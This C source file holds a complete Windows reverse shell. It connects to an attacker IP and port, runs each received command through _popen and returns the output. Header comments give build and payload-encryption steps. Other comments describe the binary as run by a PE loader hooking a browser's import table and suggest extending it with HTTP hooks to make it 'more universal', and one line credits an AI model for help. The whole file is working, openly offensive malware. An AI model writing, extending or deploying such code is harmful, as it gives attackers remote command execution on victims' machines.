/*
** p4p1: http://leosmith.wtf/
** Created on: Wed 25 Nov 2026 01:28:03 PM CET
** main.c
** File description:
** thx claude - x86_64-w64-mingw32-gcc shell.c -o shell.exe -lws2_32 -O0 -fno-builtin
**            - python ~/payload/swiss_parse.py cipher -o - -l c -f ./shell.exe 2> file.c
*/

#define IP "192.168.0.4"
#define PORT 4444

#include <winsock2.h>
#include <windows.h>
#include <stdio.h>
#pragma comment(lib, "ws2_32.lib")

// Here is the source code of the .exe ran by the PE loader where we hooked the IAT
// as you can see here there is only ws32 calls 0 functions that chrome would understand.
// You can extend this POC by hooking the windows HTTP functions clearly and make this more
// universal <3

int main() {
    WSADATA wsa;
    WSAStartup(MAKEWORD(2,2), &wsa);

    SOCKET s = WSASocket(AF_INET, SOCK_STREAM, IPPROTO_TCP, NULL, 0, 0);

    struct sockaddr_in server = {0};
    server.sin_family = AF_INET;
    server.sin_port = htons(PORT);
    server.sin_addr.s_addr = inet_addr(IP);

    connect(s, (struct sockaddr*)&server, sizeof(server));

    char buf[4096];
    int n;
    while ((n = recv(s, buf, sizeof(buf)-1, 0)) > 0) {
        buf[n] = 0;
        FILE *fp = _popen(buf, "r");
        char out[4096];
        char result[8192] = {0};
        while (fgets(out, sizeof(out), fp))
            strncat(result, out, sizeof(result)-strlen(result)-1);
        _pclose(fp);
        send(s, result, strlen(result), 0);
    }

    closesocket(s);
    WSACleanup();
    return 0;
}
